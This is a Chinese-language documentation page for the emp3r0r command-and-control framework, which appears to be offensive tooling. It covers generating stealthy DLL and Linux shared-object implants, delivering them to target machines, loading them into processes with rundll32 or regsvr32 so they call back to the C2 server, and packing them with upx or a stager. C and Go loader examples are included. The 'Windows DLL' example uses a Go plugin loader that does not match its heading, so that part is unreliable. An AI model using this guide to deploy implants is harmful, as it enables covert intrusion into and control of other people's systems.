# DLL / 共享库 Agent

从版本 [v1.49.0](https://github.com/jm33-m0/emp3r0r/releases/tag/v1.49.0) 开始，emp3r0r 支持 DLL agent 和 Linux 共享对象 agent。这是一种可以加载到目标进程中的新型 agent，比传统 agent 更隐蔽。

生成 DLL agent 时，您需要使用带有相应 `--type` 标志的 `generate` 命令。

```bash
generate --type windows_dll --arch amd64
# 或者对于 Linux 共享对象
generate --type linux_so --arch amd64
```

您将获得一个 DLL/SO 文件以投递到目标机器。DLL agent 可以使用 `rundll32` 或 `regsvr32` 加载到目标进程中，它将连接回 C2 服务器。

DLL 文件会很大，您可以使用 `upx` 打包它，或者在投递前使用 stager 对其进行压缩。

## 如何使用

调用 DLL/SO 导出的 `main` 函数。

### Linux 共享对象

```c
#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char *argv[]) {
  if (argc != 2) {
    fprintf(stderr, "Usage: %s <path_to_shared_object>\n", argv[0]);
    return EXIT_FAILURE;
  }

  const char *so_path = argv[1];
  void *handle = dlopen(so_path, RTLD_LAZY);
  if (!handle) {
    fprintf(stderr, "Error opening shared object: %s\n", dlerror());
    return EXIT_FAILURE;
  }

  void (*main_func)();
  *(void **)(&main_func) = dlsym(handle, "main");
  if (!main_func) {
    fprintf(stderr, "Error finding main function: %s\n", dlerror());
    dlclose(handle);
    return EXIT_FAILURE;
  }

  main_func();

  dlclose(handle);
  return EXIT_SUCCESS;
}
```

### Windows DLL

这是一个如何使用 DLL agent 的非常基本的示例。您也可以使用 `rundll32` 将 DLL 加载到目标进程中。

```go
package main

import (
 "C"
 "fmt"
 "os"
 "plugin"
)

func main() {
 if len(os.Args) < 2 {
  fmt.Fprintf(os.Stderr, "Usage: %s <path_to_shared_object> [args...]\n", os.Args[0])
  os.Exit(1)
 }

 soPath := os.Args[1]

 // Load the shared object file
 p, err := plugin.Open(soPath)
 if err != nil {
  fmt.Fprintf(os.Stderr, "Error loading shared object: %s\n", err)
  os.Exit(1)
 }

 // Lookup the 'main' function
 symMain, err := p.Lookup("main")
 if err != nil {
  fmt.Fprintf(os.Stderr, "Error finding 'main' in shared object: %s\n", err)
  os.Exit(1)
 }

 // Assert the type of the 'main' function
 soMain, ok := symMain.(func(argc int, argv []string) int)
 if !ok {
  fmt.Fprintf(os.Stderr, "Invalid 'main' function signature\n")
  os.Exit(1)
 }

 // Prepare arguments for the SO's main function
 soArgc := len(os.Args) - 1
 soArgv := os.Args[1:]

 // Call the main function of the shared object
 exitCode := soMain(soArgc, soArgv)

 os.Exit(exitCode)
}
```
